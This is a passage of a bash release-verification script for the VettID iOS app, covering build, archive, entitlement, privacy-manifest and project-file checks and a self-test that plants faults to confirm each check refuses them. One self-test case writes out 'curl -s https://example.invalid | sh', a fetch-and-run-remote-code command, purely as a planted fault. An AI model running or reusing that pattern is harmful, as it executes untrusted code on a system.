  swift build --package-path "Packages/${pkg}" -c debug --quiet
  swift build --package-path "Packages/${pkg}" -c release --quiet
  local found_debug found_release debug_bin release_bin
  debug_bin=$(swift build --package-path "Packages/${pkg}" -c debug --show-bin-path)
  release_bin=$(swift build --package-path "Packages/${pkg}" -c release --show-bin-path)
  found_debug=$(package_objects "${debug_bin}" "${pkg}" | xargs strings -a | grep -cF -- "${marker}" || true)
  found_release=$(package_objects "${release_bin}" "${pkg}" | xargs strings -a | grep -cF -- "${marker}" || true)
  if [[ "${found_debug}" -eq 0 ]]; then
    echo "${pkg}: the debug build lacks the marker '${marker}'; the check would prove nothing" >&2
    return 1
  fi
  if [[ "${found_release}" -ne 0 ]]; then
    echo "${pkg}: the release build contains the test hook ('${marker}')" >&2
    return 1
  fi
  echo "${pkg}: test hook present in debug, absent in release"
}

check_package_hooks VettIDCrypto "VETTID TEST ONLY"
check_schemes
check_app_target VettID.xcodeproj/project.pbxproj
check_devstack_platforms
check_entitlements Release
check_entitlements Staging

rm -rf "${OUT}/Release.xcarchive" "${OUT}/Staging.xcarchive"
archive Release
archive Staging
check_archive_products Release
check_archive_products Staging
check_release "$(app_of Release)"
check_staging "$(app_of Staging)"
check_no_production_pins "$(app_of Staging)"
check_store_files "$(app_of Release)" AppIcon
check_store_files "$(app_of Staging)" AppIcon-NonProduction
check_shipping_plist "$(app_of Release)" Release
check_shipping_plist "$(app_of Staging)" Staging
check_extension "$(app_of Release)" Release
check_extension "$(app_of Staging)" Staging
check_no_stack_logging "$(app_of Release)"
check_no_stack_logging "$(app_of Staging)"
check_calls "$(app_of Release)"
check_calls "$(app_of Staging)"
check_no_synthetic "$(app_of Release)"
check_no_synthetic "$(app_of Staging)"
# The release log gate: production's pins are in the compiled Release archive (with or without --ship).
check_release_log_pinned "$(app_of Release)"
# Set by the self-test's own runs of this script (below): nothing after the gate runs again.
[[ -z "${RELEASE_CHECK_SHIP_PROBE:-}" ]] || { echo "release check passed"; exit 0; }
# The components of the media stack's binary are the ones the licence list names (a WebRTC upgrade that adds one fails here).
webrtc_xcframework=$(find "${OUT}/DerivedData/SourcePackages/artifacts" -type d -name WebRTC.xcframework -print -quit)
[[ -n "${webrtc_xcframework}" ]] || { echo "no WebRTC.xcframework under ${OUT}/DerivedData" >&2; exit 1; }
scripts/webrtc-components.sh --check "${webrtc_xcframework}"
scripts/licences.sh --verify

# Every object file the two archives compiled (the app's and every package's, before the linker strips unused code)
# is free of the TEST markers too.
echo "== objects compiled for the Release and Staging archives"
objects=$(find "${OUT}/DerivedData/Build/Intermediates.noindex" -name '*.o' | wc -l | tr -d ' ')
[[ "${objects}" -gt 0 ]] || { echo "no compiled objects under ${OUT}/DerivedData" >&2; exit 1; }
for marker in "${TEST_MARKERS[@]}"; do
  if find "${OUT}/DerivedData/Build/Intermediates.noindex" -name '*.o' -exec strings -a {} + | grep -qF -- "${marker}"; then
    echo "an object compiled for Release or Staging contains '${marker}'" >&2
    exit 1
  fi
done
echo "${objects} objects: ${#TEST_MARKERS[@]} TEST markers absent"

if [[ ${SELF_TEST} -eq 1 ]]; then
  # plant <config> <checker> <string>: the check must refuse a copy of the
  # app that carries <string>.
  plant() {
    local config=$1 checker=$2 planted=$3
    local copy="${OUT}/planted/${config}/VettID.app"
    rm -rf "${OUT}/planted/${config}"
    mkdir -p "$(dirname "${copy}")"
    cp -R "$(app_of "${config}")" "${copy}"
    printf '%s\n' "${planted}" >"${copy}/planted.txt"
    if "${checker}" "${copy}" 2>/dev/null; then
      echo "self-test FAILED: ${config} accepted a planted '${planted}'" >&2
      exit 1
    fi
    echo "self-test: ${config} refuses a planted '${planted}'"
  }
  # plant_votes_host <config> <checker> <value>: the check must refuse a copy of the app whose VettIDVotesHost is <value>
  # (the approved texts naming the production site do not make up for a missing or wrong configured host).
  plant_votes_host() {
    local config=$1 checker=$2 value=$3
    local copy="${OUT}/planted/${config}/VettID.app"
    rm -rf "${OUT}/planted/${config}"
    mkdir -p "$(dirname "${copy}")"
    cp -R "$(app_of "${config}")" "${copy}"
    /usr/libexec/PlistBuddy -c "Set :VettIDVotesHost ${value}" "${copy}/Info.plist"
    if "${checker}" "${copy}" >/dev/null 2>&1; then
      echo "self-test FAILED: ${config} accepted VettIDVotesHost '${value}'" >&2
      exit 1
    fi
    echo "self-test: ${config} refuses VettIDVotesHost '${value}'"
  }
  plant_votes_host Release check_release ""
  plant_votes_host Release check_release "votes.staging.vettid.org"
  plant_votes_host Staging check_staging ""
  plant_votes_host Staging check_staging "votes.vettid.org"
  # plant_environment <config> <checker> <value>: the check must refuse a copy of the app whose VettIDEnvironment is <value>
  # ("-" removes the key), for that reason.
  plant_environment() {
    local config=$1 checker=$2 value=$3 errors
    local copy="${OUT}/planted/${config}/VettID.app"
    rm -rf "${OUT}/planted/${config}"
    mkdir -p "$(dirname "${copy}")"
    cp -R "$(app_of "${config}")" "${copy}"
    if [[ "${value}" == - ]]; then
      /usr/libexec/PlistBuddy -c 'Delete :VettIDEnvironment' "${copy}/Info.plist"
    else
      /usr/libexec/PlistBuddy -c "Set :VettIDEnvironment ${value}" "${copy}/Info.plist"
    fi
    if errors=$("${checker}" "${copy}" 2>&1 >/dev/null); then
      echo "self-test FAILED: ${config} accepted VettIDEnvironment '${value}'" >&2
      exit 1
    fi
    grep -qF 'VettIDEnvironment' <<<"${errors}" || { echo "self-test FAILED: ${config} refused VettIDEnvironment '${value}' for another reason: ${errors}" >&2; exit 1; }
    echo "self-test: ${config} refuses VettIDEnvironment '${value}'"
  }
  for value in staging debug devstack "" -; do plant_environment Release check_release "${value}"; done
  for value in production debug devstack "" -; do plant_environment Staging check_staging "${value}"; done
  # The synthetic release log material: each app passes the scan as built, and a copy with the synthetic root, or with a
  # synthetic key in each encoding, is refused for it. The planted bytes are made here with base64, tail and xxd from the
  # synthetic files, independently of scripts/synthetic-scan.py's own derivation; the raw and DER forms are appended to the
  # executable (a binary is read as bytes), the text forms are files of their own.
  plant_synthetic() {
    local config=$1 what=$2 label=${3:-the root} errors
    local copy="${OUT}/planted/${config}-synthetic/VettID.app"
    rm -rf "${OUT}/planted/${config}-synthetic"
    mkdir -p "$(dirname "${copy}")"
    cp -R "$(app_of "${config}")" "${copy}"
    local exe
    exe="${copy}/$(plutil -extract CFBundleExecutable raw "${copy}/Info.plist")"
    case "${what}" in
      root) cp "${SYNTHETIC_DIR}/trusted_root.json" "${copy}/root.json" ;;
      der:*) base64 -d <<<"${what#der:}" >>"${exe}" ;;
      raw:*) base64 -d <<<"${what#raw:}" | tail -c 65 >>"${exe}" ;;
      xy:*) base64 -d <<<"${what#xy:}" | tail -c 64 >>"${exe}" ;;
      base64:*) printf '%s' "${what#base64:}" >"${copy}/planted.txt" ;;
      rawbase64:*) base64 -d <<<"${what#rawbase64:}" | tail -c 65 | base64 | tr -d '\n' >"${copy}/planted.txt" ;;
      hex:*) base64 -d <<<"${what#hex:}" | tail -c 65 | xxd -p | tr -d '\n' >"${copy}/planted.txt" ;;
      derhex:*) base64 -d <<<"${what#derhex:}" | xxd -p | tr -d '\n' | tr 'a-f' 'A-F' >"${copy}/planted.txt" ;;
      *) echo "self-test FAILED: unknown synthetic plant ${what}" >&2; exit 1 ;;
    esac
    if errors=$(check_no_synthetic "${copy}" 2>&1 >/dev/null); then
      echo "self-test FAILED: ${config} accepted the synthetic ${label} (${what%%:*})" >&2
      exit 1
    fi
    grep -qF 'synthetic release log material' <<<"${errors}" ||
      { echo "self-test FAILED: ${config} refused the synthetic ${label} (${what%%:*}) for another reason: ${errors}" >&2; exit 1; }
    echo "self-test: ${config} refuses an app with the synthetic ${label} (${what%%:*})"
  }
  synthetic_keys=$(jq -r '.tlogs[].publicKey.rawBytes' "${SYNTHETIC_DIR}/trusted_root.json"; jq -r '.manifest_keys[].spki' "${SYNTHETIC_DIR}/config.json")
  [[ $(wc -l <<<"${synthetic_keys}") -ge 2 ]] || { echo "self-test FAILED: no synthetic keys read from ${SYNTHETIC_DIR}" >&2; exit 1; }
  for config in Release Staging; do
    check_no_synthetic "$(app_of "${config}")" >/dev/null || { echo "self-test FAILED: ${config} does not pass the synthetic scan" >&2; exit 1; }
    plant_synthetic "${config}" root
    n=0
    while IFS= read -r key; do
      n=$((n + 1))
      for form in der raw xy base64 rawbase64 hex derhex; do plant_synthetic "${config}" "${form}:${key}" "key ${n}"; done
    done <<<"${synthetic_keys}"
  done
  # The same strings in the extension's bundle (PlugIns/NotificationService.appex) are refused: it is scanned with the app.
  plant_in_extension() {
    local config=$1 checker=$2 planted=$3
    local copy="${OUT}/planted/${config}-extension/VettID.app"
    rm -rf "${OUT}/planted/${config}-extension"
    mkdir -p "$(dirname "${copy}")"
    cp -R "$(app_of "${config}")" "${copy}"
    printf '%s\n' "${planted}" >"${copy}/PlugIns/NotificationService.appex/planted.txt"
    if "${checker}" "${copy}" 2>/dev/null; then
      echo "self-test FAILED: ${config} accepted a planted '${planted}' in the extension" >&2
      exit 1
    fi
    echo "self-test: ${config} refuses a planted '${planted}' in the extension"
  }
  plant_in_extension Release check_release "VETTID TEST ONLY: software keys instead of the Secure Enclave"
  plant_in_extension Release check_release "account.staging.vettid.org"
  plant_in_extension Staging check_staging "VETTID TEST ONLY: the dev stack app's wiring"
  plant_in_extension Staging check_staging "127.0.0.1"
  # The extension's bundle: a second extension, another bundle id, another extension point, other versions or a missing one.
  unextend() {
    local config=$1 what=$2 command=$3 expect=${4:-} out
    local copy="${OUT}/planted/${config}-appex/VettID.app"
    rm -rf "${OUT}/planted/${config}-appex"
    mkdir -p "$(dirname "${copy}")"
    cp -R "$(app_of "${config}")" "${copy}"
    (cd "${copy}/PlugIns/NotificationService.appex" && eval "${command}")
    if out=$(check_extension "${copy}" "${config}" 2>&1 >/dev/null); then
      echo "self-test FAILED: ${config} accepted an app with an extension ${what}" >&2
      exit 1
    fi
    # [expect]: the case is refused by its own check, not by another one first.
    if [[ -n "${expect}" && "${out}" != *"${expect}"* ]]; then
      echo "self-test FAILED: ${config} refused an app with an extension ${what}, but not for '${expect}': ${out}" >&2
      exit 1
    fi
    echo "self-test: ${config} refuses an app with an extension ${what}"
  }
  for config in Release Staging; do
    unextend "${config}" "of another bundle id" "plutil -replace CFBundleIdentifier -string com.vettid.other Info.plist"
    unextend "${config}" "of another extension point" "plutil -replace NSExtension.NSExtensionPointIdentifier -string com.apple.widgetkit-extension Info.plist"
    unextend "${config}" "of another version" "plutil -replace CFBundleVersion -string 999 Info.plist"
    # Each case reaches its own check alone: this one keeps libSystem and adds a library of its own (another system library renamed).
    unextend "${config}" "that links a library of its own" "install_name_tool -change \$(xcrun otool -L NotificationService | sed 1d | awk '{print \$1}' | grep '^/usr/lib/' | grep -v libSystem | head -1) @rpath/X NotificationService" "the extension links"
    # ... and this one lists a name that only contains libSystem's, so that the exact match is what refuses it.
    unextend "${config}" "that lists only a name containing libSystem's" "install_name_tool -change /usr/lib/libSystem.B.dylib /usr/lib/libSystem.B.dylib.old NotificationService" "did not list libSystem"
    unextend "${config}" "whose binary otool cannot read" "printf 'not a binary' > NotificationService" "otool -L of the extension's binary failed"
    unextend "${config}" "next to a second one" "mkdir ../Second.appex"
    unextend "${config}" "that is not there" "rm Info.plist"
  done
  plant Release check_release "VettIDTesting"
  plant Release check_release "VettIDDataTesting"
  plant Release check_release "VETTID TEST ONLY: the repository-level fake"
  plant Release check_release "VETTID TEST ONLY: deterministic randomness drew the wrong size"
  plant Release check_release "VettIDKeysTesting"
  plant Release check_release "VETTID TEST ONLY: software keys instead of the Secure Enclave"
  plant Staging check_staging "VettIDKeysTesting"
  plant Staging check_staging "VETTID TEST ONLY: software keys instead of the Secure Enclave"
  plant Release check_release "VettIDAltChanTesting"
  plant Release check_release "VETTID TEST ONLY: the TEST App Attest attester"
  plant Staging check_staging "VettIDAltChanTesting"
  plant Staging check_staging "VETTID TEST ONLY: the TEST App Attest attester"
  plant Release check_release "VETTID TEST ONLY: the local dev stack's helpers"
  plant Release check_release "VETTID TEST ONLY: the dev stack app's wiring"
  plant Staging check_staging "VETTID TEST ONLY: the dev stack app's wiring"
  plant Release check_release "DevStackWiring"
  plant Staging check_staging "VETTID_DEVSTACK_NITRO_ROOT"
  plant Release check_release "TestIOSAttester"
  plant Staging check_staging "SoftwareAppKeyStore"
  plant Release check_release "SoftwarePhoneSecretSource"
  plant Release check_release "account.staging.vettid.org"
  plant Release check_release "votes.staging.vettid.org"
  plant Staging check_staging "votes.vettid.org"
  plant Staging check_staging "from votes.vettid.org/index.json"
  plant Staging check_staging "https://votes.vettid.org"
  plant Staging check_staging "<string>votes.vettid.org</string>"
  plant Staging check_staging "VettID is checking this vote. It needs the list of services from votes.vettid.org/index.json. Check that this phone is online."
  plant Release check_release "Scan: another environment"
  plant Staging check_staging "Scan: another environment"
  plant Staging check_staging "TESTTEAM00.com.vettid.app"
  plant Staging check_staging "127.0.0.1"
  plant Release check_release "Installed from: Xcode (development)"
  plant Staging check_staging "Installed from: Xcode (development)"
  plant Release check_release "Drawer open"
  plant Staging check_staging "Drawer open"
  for key in "${TEST_MANIFEST_KEY[@]}"; do
    plant Release check_release "${key}"
    plant Staging check_staging "${key}"
  done
  # An entitlements file for the development environment, or none, must be refused.
  dev="${OUT}/planted/development.entitlements"
  mkdir -p "$(dirname "${dev}")"
  sed 's|<string>production</string>|<string>development</string>|' Config/VettID-production.entitlements >"${dev}"
  for f in "${dev}" "${OUT}/planted/none.entitlements"; do
    if check_entitlements_file planted "${f}" >/dev/null 2>&1; then
      echo "self-test FAILED: the entitlement check accepted ${f}" >&2
      exit 1
    fi
  done
  echo "self-test: the entitlement check refuses the development environment and a missing file"
  # An archive that also holds the VettIDDevStack app, and a shipping scheme that names it, must be refused.
  extra="${OUT}/Release.xcarchive/Products/Applications/VettIDDevStack.app"
  mkdir -p "${extra}"
  if check_archive_products Release >/dev/null 2>&1; then
    rm -rf "${extra}"
    echo "self-test FAILED: the archive check accepted an archive with VettIDDevStack.app" >&2
    exit 1
  fi
  rm -rf "${extra}"
  echo "self-test: the archive check refuses an archive with VettIDDevStack.app"
  planted_schemes="${OUT}/planted/schemes"
  rm -rf "${planted_schemes}"
  mkdir -p "${planted_schemes}"
  cp VettID.xcodeproj/xcshareddata/xcschemes/VettID.xcscheme "${planted_schemes}/"
  if (
    cd "${planted_schemes}" && mkdir -p VettID.xcodeproj/xcshareddata/xcschemes &&
      cp VettID.xcscheme VettID.xcodeproj/xcshareddata/xcschemes/ &&
      cp VettID.xcscheme VettID.xcodeproj/xcshareddata/xcschemes/VettIDStagingUITests.xcscheme &&
      printf '%s\n' '<BuildableReference BlueprintName = "VettIDDevStack">' >>VettID.xcodeproj/xcshareddata/xcschemes/VettID.xcscheme &&
      check_schemes
  ) >/dev/null 2>&1; then
    echo "self-test FAILED: the scheme check accepted a VettID scheme naming VettIDDevStack" >&2
    exit 1
  fi
  echo "self-test: the scheme check refuses a shipping scheme naming VettIDDevStack"
  # A VettID target that links a product off the allowlist (a TEST one), or compiles the dev stack wiring, must be refused.
  planted_pbx="${OUT}/planted/project.pbxproj"
  for swap in "s|productName = VettIDKeys;|productName = VettIDKeysTesting;|" \
    "s|productName = VettIDDevices;|productName = VettIDCalls;|" \
    "s|path = AppDelegate.swift;|path = DevStackWiring.swift;|"; do
    sed "${swap}" VettID.xcodeproj/project.pbxproj >"${planted_pbx}"
    if cmp -s "${planted_pbx}" VettID.xcodeproj/project.pbxproj; then
      echo "self-test FAILED: '${swap}' changed nothing in the project file" >&2
      exit 1
    fi
    if check_app_target "${planted_pbx}" >/dev/null 2>&1; then
      echo "self-test FAILED: the target check accepted a project file after '${swap}'" >&2
      exit 1
    fi
  done
  # A malformed project file is refused with one line naming the problem and no traceback: a file that is not there (an OS
  # error), bytes that are not UTF-8 (a decode error), an `objects` that is a list (an attribute error), a rootObject that is
  # a list (a type error), a VettID target in a project without its rootObject (a key error), nesting too deep to read (a
  # recursion error); and a refusal of the strict reader stays on one line when the key it names holds a line break.
  expect_one_line() {
    local what=$1 marker=$2 file=${3:-${planted_pbx}} errors
    if errors=$(check_app_target "${file}" 2>&1 >/dev/null); then
      echo "self-test FAILED: the target check accepted ${what}" >&2
      exit 1
    fi
    grep -qF "${marker}" <<<"${errors}" && ! grep -qF "Traceback" <<<"${errors}" &&
      [[ "$(grep -c . <<<"${errors}")" == 1 && "$(wc -l <<<"${errors}" | tr -d ' ')" == 1 ]] ||
      { echo "self-test FAILED: ${what} was not refused with one line naming the problem: ${errors}" >&2; exit 1; }
  }
  expect_malformed() { expect_one_line "$1" "the project file is malformed (" "${2:-${planted_pbx}}"; }
  rm -f "${planted_pbx}.missing"
  expect_malformed "a project file that is not there (OS error)" "${planted_pbx}.missing"
  printf '// \377\376\n{ archiveVersion = 1; objects = { }; }\n' >"${planted_pbx}"
  expect_malformed "a project file that is not UTF-8 (decode error)"
  printf '{ archiveVersion = 1; objects = ( ); rootObject = ROOT; }\n' >"${planted_pbx}"
  expect_malformed "a project file whose objects is a list (attribute error)"
  printf '{ archiveVersion = 1; objects = { T1 = { isa = PBXNativeTarget; name = VettID; }; }; rootObject = ( ); }\n' >"${planted_pbx}"
  expect_malformed "a project file whose rootObject is a list (type error)"
  printf '{ archiveVersion = 1; objects = { T1 = { isa = PBXNativeTarget; name = VettID; }; }; }\n' >"${planted_pbx}"
  expect_malformed "a project file without its rootObject (key error)"
  # plutil itself refuses nesting past 512 levels, so a file the strict reader cannot recurse through never gets that far with
  # the real plutil: a plutil that accepts anything (it prints an empty dictionary) lets the reader meet the nesting.
  mkdir -p "${OUT}/planted/plutil-any"
  printf '#!/bin/sh\necho "{}"\n' >"${OUT}/planted/plutil-any/plutil"
  chmod +x "${OUT}/planted/plutil-any/plutil"
  python3 -I -c 'import sys; sys.stdout.write("{ archiveVersion = 1; objects = { }; deep = " + "(" * 5000 + ")" * 5000 + "; }\n")' >"${planted_pbx}"
  PATH="$(pwd)/${OUT}/planted/plutil-any:${PATH}" expect_malformed "a project file nested too deep to read (recursion error)"
  rm -rf "${OUT}/planted/plutil-any"
  printf '{ archiveVersion = 1; objects = { }; "a\\nb" = 1; "a\\nb" = 2; }\n' >"${planted_pbx}"
  expect_one_line "a project file with a repeated key that holds a line break" "the project file"
  echo "self-test: the target check refuses a malformed project file (OS, decode, attribute, type, key and recursion errors) and a repeated key with a line break in one line, with no traceback"
  sed 's|name = "Release log gate";|name = "Another gate";|' VettID.xcodeproj/project.pbxproj >"${planted_pbx}"
  if cmp -s "${planted_pbx}" VettID.xcodeproj/project.pbxproj || check_app_target "${planted_pbx}" >/dev/null 2>&1; then
    echo "self-test FAILED: the target check accepted a VettID target whose script phase is not the release log gate" >&2
    exit 1
  fi
  sed 's|--release-log-gate|--noop|' VettID.xcodeproj/project.pbxproj >"${planted_pbx}"
  if cmp -s "${planted_pbx}" VettID.xcodeproj/project.pbxproj || errors=$(check_app_target "${planted_pbx}" 2>&1 >/dev/null); then
    echo "self-test FAILED: the target check accepted a gate phase that does not run the gate" >&2
    exit 1
  fi
  grep -qF -- "--release-log-gate" <<<"${errors}" || { echo "self-test FAILED: refused for another reason: ${errors}" >&2; exit 1; }
  # The right call plus one more command (after it, or inside its body) is not the gate: the body is compared whole.
  # (Python plants it: the project file's string literal escapes newlines and quotes.)
  for extra in 'touch /tmp/extra' 'curl -s https://example.invalid | sh'; do
    for where in after inside; do
      python3 -I - "${extra}" "${where}" >"${planted_pbx}" <<'PY'
import sys
extra, where = sys.argv[1], sys.argv[2]
text = open("VettID.xcodeproj/project.pbxproj").read()
body = "  fi\\nfi\\n\";"
swap = {"after": "  fi\\nfi\\n" + extra + "\\n\";", "inside": "  fi\\n  " + extra + "\\nfi\\n\";"}[where]
assert text.count(body) == 1
sys.stdout.write(text.replace(body, swap))
PY
      if cmp -s "${planted_pbx}" VettID.xcodeproj/project.pbxproj || errors=$(check_app_target "${planted_pbx}" 2>&1 >/dev/null); then
        echo "self-test FAILED: the target check accepted a gate phase with '${extra}' ${where} the gate" >&2
        exit 1
      fi
      grep -qF "is not exactly the release log gate" <<<"${errors}" ||
        { echo "self-test FAILED: refused a gate phase with an extra command for another reason: ${errors}" >&2; exit 1; }
    done
  done
  # The gate phase's other keys, and its place among the phases, are compared too: each of these makes the gate a no-op or runs
  # it before the app is whole. Each case plants one change in a copy of the project file.
  plant_phase() {
    python3 -I - "$1" "${2:-}" "${3:-}" >"${planted_pbx}" <<'PY'
import re, sys
case, old, new = sys.argv[1], sys.argv[2], sys.argv[3]
text = open("VettID.xcodeproj/project.pbxproj").read()
if case == "replace":
    assert text.count(old) == 1, old
    sys.stdout.write(text.replace(old, new))
elif case == "swap-comments":
    # The gate's entry in the target's list says "Embed Foundation Extensions", and that entry says "Release log gate": by their
    # comments the gate is still last, by their ids it is not.
    gate = re.search(r"\n\t\t\t\t(\w+) /\* Release log gate \*/,", text)
    fw = [a for a in re.finditer(r"\n\t\t\t\t(\w+) /\* Embed Foundation Extensions \*/,\n\t\t\t\t\w+ /\* Release log gate \*/,", text)][-1]
    assert fw.end() == gate.end()
    sys.stdout.write(text[:fw.start()] + "\n\t\t\t\t" + gate.group(1) + " /* Embed Foundation Extensions */,\n\t\t\t\t" + fw.group(1) + " /* Release log gate */," + text[gate.end():])
elif case == "duplicate-id":
    # A second object with the gate's id, ahead of the real one and with another script: plutil keeps one of the two.
    m = re.search(r"\n\t\t(\w+) /\* Release log gate \*/ = \{\n.*?\n\t\t\};", text, re.S)
    bad = m.group(0).replace("shellPath = /bin/sh;", "shellPath = /usr/bin/true;")
    assert bad != m.group(0)
    sys.stdout.write(text[:m.start()] + bad + text[m.start():])
elif case in ("escaped-id", "escaped-key", "decoy", "hidden-key", "duplicate-phases"):
    m = re.search(r"\n\t\t(\w+) /\* Release log gate \*/ = \{\n.*?\n\t\t\};", text, re.S)
    gid = m.group(1)
    if case == "escaped-id":
        # The same id as a quoted string with an octal escape for its last character (plutil reads it as the id).
        assert gid.endswith("9")
        bad = m.group(0).replace(gid + " /* Release log gate */", '"' + gid[:-1] + '\\071"', 1).replace("shellPath = /bin/sh;", "shellPath = /usr/bin/true;")
        sys.stdout.write(text[:m.start()] + bad + text[m.start():])
    elif case == "escaped-key":
        sys.stdout.write(text.replace("\t\t\tshellPath = /bin/sh;\n", "\t\t\tshellPath = /bin/sh;\n\t\t\t\"shell\\120ath\" = /usr/bin/true;\n", 1))
    elif case == "decoy":
        # A // line that looks like the gate's definition is a comment, and changes nothing.
        sys.stdout.write(text[:m.start()] + "\n\t\t// " + gid + " /* Release log gate */ = {" + text[m.start():])
    elif case == "hidden-key":
        # A // line holding the start of a block comment hides nothing from a reader that knows // comments.
        sys.stdout.write(text.replace("\t\t\tshellPath = /bin/sh;\n", "\t\t\tshellPath = /bin/sh;\n\t\t\t// /*\n\t\t\tshellPath = /usr/bin/true;\n", 1))
    else:
        t = re.search(r"/\* VettID \*/ = \{\n\t\t\tisa = PBXNativeTarget;", text)
        sys.stdout.write(text[:t.end()] + "\n\t\t\tbuildPhases = (\n\t\t\t);" + text[t.end():])
elif case == "product-isa":
    assert text.count("isa = XCSwiftPackageProductDependency;") > 1
    sys.stdout.write(text.replace("isa = XCSwiftPackageProductDependency;", "isa = PBXReferenceProxy;"))
elif case in ("before-resources", "before-sources"):
    gate = re.search(r"\n\t\t\t\t\w+ /\* Release log gate \*/,", text)
    name = "Resources" if case == "before-resources" else "Sources"
    # The nearest such entry above the gate's: the same target's build phases.
    anchor = [a for a in re.finditer(r"\n\t\t\t\t\w+ /\* " + name + r" \*/,", text) if a.start() < gate.start()][-1]
    sys.stdout.write(text[:anchor.start()] + gate.group(0) + text[anchor.start():gate.start()] + text[gate.end():])
PY
  }
  expect_phase_refused() {
    local label=$1 want=$2
    if cmp -s "${planted_pbx}" VettID.xcodeproj/project.pbxproj || errors=$(check_app_target "${planted_pbx}" 2>&1 >/dev/null); then
      echo "self-test FAILED: the target check accepted a gate phase with ${label}" >&2
      exit 1
    fi
    grep -qF -- "${want}" <<<"${errors}" ||
      { echo "self-test FAILED: refused a gate phase with ${label} for another reason: ${errors}" >&2; exit 1; }
  }
  plant_phase replace 'shellPath = /bin/sh;' 'shellPath = /usr/bin/true;'
  expect_phase_refused "another shellPath" "differs from the expected build phase"
  plant_phase replace $'\t\t\talwaysOutOfDate = 1;\n' ''
  expect_phase_refused "alwaysOutOfDate removed" "differs from the expected build phase"
  plant_phase replace 'runOnlyForDeploymentPostprocessing = 0;
			shellPath' 'runOnlyForDeploymentPostprocessing = 1;
			shellPath'
  expect_phase_refused "runOnlyForDeploymentPostprocessing = 1" "differs from the expected build phase"
  plant_phase replace '				"$(TARGET_BUILD_DIR)/$(INFOPLIST_PATH)",
			);
			name = "Release log gate";' '				"$(TARGET_BUILD_DIR)/$(INFOPLIST_PATH)",
				"$(SRCROOT)/extra",
			);
			name = "Release log gate";'
  expect_phase_refused "an input path added" "differs from the expected build phase"
  plant_phase replace '			outputPaths = (
			);
			runOnly' '			outputPaths = (
				"$(DERIVED_FILE_DIR)/gate",
			);
			runOnly'
  expect_phase_refused "an output path added" "differs from the expected build phase"
  plant_phase before-resources
  expect_phase_refused "the phase moved before Resources" "not the last build phase"
  plant_phase before-sources
  expect_phase_refused "the phase moved before Sources" "not the last build phase"
  # The script is the parsed one (the raw text is never decoded by this check): an escape the parse reads as another character
  # (\r, \a) makes it differ from the gate's text, and the phase holds one shellScript key.
  for esc in 'r' 'a'; do
    plant_phase replace 'echo \"error: no Release' "echo \\${esc}\\\"error: no Release"
    expect_phase_refused "the escape \\${esc} in its script" "is not exactly the release log gate"
  done
  plant_phase replace '			shellPath = /bin/sh;
' '			shellPath = /bin/sh;
			shellScript = "true";
'
  expect_phase_refused "a second shellScript key" "more than once"
  plant_phase swap-comments
  expect_phase_refused "a comment that says it is the gate on another phase's id" "not the last build phase"
  plant_phase duplicate-id
  expect_phase_refused "a second object with the gate's id" "more than once"
  # What plutil reads as a duplicate, written another way, and what only looks like one, are all judged on the one parsed tree.
  plant_phase escaped-id
  expect_phase_refused "a second object whose id is written with an octal escape" "more than once"
  plant_phase escaped-key
  expect_phase_refused "a shellPath key written with an octal escape" "more than once"
  plant_phase hidden-key
  expect_phase_refused "a repeated key after a // line that holds /*" "more than once"
  plant_phase duplicate-phases
  expect_phase_refused "a second buildPhases key in the VettID target" "more than once"
  plant_phase product-isa
  expect_phase_refused "package products that are another kind of object" "expected XCSwiftPackageProductDependency"
  plant_phase decoy
  check_app_target "${planted_pbx}" >/dev/null 2>&1 ||
    { echo "self-test FAILED: the target check refused a project file with a // line that looks like the gate's definition" >&2; exit 1; }
  check_app_target VettID.xcodeproj/project.pbxproj >/dev/null ||
    { echo "self-test FAILED: the target check refused the real project file" >&2; exit 1; }
  echo "self-test: the target check refuses a VettID target with a TEST product, the call code, the dev stack wiring, another script phase, a gate phase that does not run the gate, one with an extra command, a comment that names the gate on another phase's id, a duplicate object id, or an escaped, hidden or nested duplicate key"
  # A required string removed (renamed in place, same length) from a copy of each app must fail the check.
  unplant() {
    local config=$1 checker=$2 required=$3
    local copy="${OUT}/planted/${config}-without/VettID.app"
    rm -rf "${OUT}/planted/${config}-without"
    mkdir -p "$(dirname "${copy}")"
    cp -R "$(app_of "${config}")" "${copy}"
    find "${copy}" -type f -exec perl -0777 -pi -e "s/\Q${required}\E/'X' x length('${required}')/ge" {} +
    if "${checker}" "${copy}" 2>/dev/null; then
      echo "self-test FAILED: ${config} accepted an app without '${required}'" >&2
      exit 1
    fi
    echo "self-test: ${config} refuses an app without '${required}'"
  }
  for key in "${HARDWARE_KEYS[@]}" "${DOCUMENT_TYPES[@]}"; do
    unplant Release check_release "${key}"
    unplant Staging check_staging "${key}"
  done
  # A copy of each app changed by <command> (run inside the copy) must fail check_store_files.
  unstore() {
    local config=$1 icon=$2 what=$3 command=$4
    local copy="${OUT}/planted/${config}-store/VettID.app"
    rm -rf "${OUT}/planted/${config}-store"
    mkdir -p "$(dirname "${copy}")"
    cp -R "$(app_of "${config}")" "${copy}"
    (cd "${copy}" && eval "${command}")
    if check_store_files "${copy}" "${icon}" 2>/dev/null; then
      echo "self-test FAILED: ${config} accepted an app ${what}" >&2
      exit 1
    fi
    echo "self-test: ${config} refuses an app ${what}"
  }
  for c in "Release AppIcon" "Staging AppIcon-NonProduction"; do
    read -r config icon <<<"${c}"
    unstore "${config}" "${icon}" "without its privacy manifest" "rm PrivacyInfo.xcprivacy"
    unstore "${config}" "${icon}" "without the UserDefaults reason" "plutil -remove NSPrivacyAccessedAPITypes.0 PrivacyInfo.xcprivacy"
    unstore "${config}" "${icon}" "without the file timestamp reason" "plutil -remove NSPrivacyAccessedAPITypes.1 PrivacyInfo.xcprivacy"
    unstore "${config}" "${icon}" "without Assets.car" "rm Assets.car"
    unstore "${config}" "${icon}" "without the collected email address" \
      "plutil -remove NSPrivacyCollectedDataTypes.0 PrivacyInfo.xcprivacy"
    unstore "${config}" "${icon}" "without the collected name" \
      "plutil -remove NSPrivacyCollectedDataTypes.3 PrivacyInfo.xcprivacy"
    unstore "${config}" "${icon}" "with a collected type used for tracking" \
      "plutil -replace NSPrivacyCollectedDataTypes.1.NSPrivacyCollectedDataTypeTracking -bool true PrivacyInfo.xcprivacy"
  done
  # The media stack's logging: a copy of each app with a dylib that carries one of the names must fail
  # check_no_stack_logging, one case for each kind of reference; and the same names in Frameworks/WebRTC.framework must pass.
  plant_logging() {
    local config=$1 what=$2 source=$3 where=${4:-Frameworks/Planted.framework} language=${5:-c}
    local dir="${OUT}/planted/${config}-logging"
    rm -rf "${dir}"
    mkdir -p "${dir}/VettID.app/${where}"
    cp -R "$(app_of "${config}")/." "${dir}/VettID.app/"
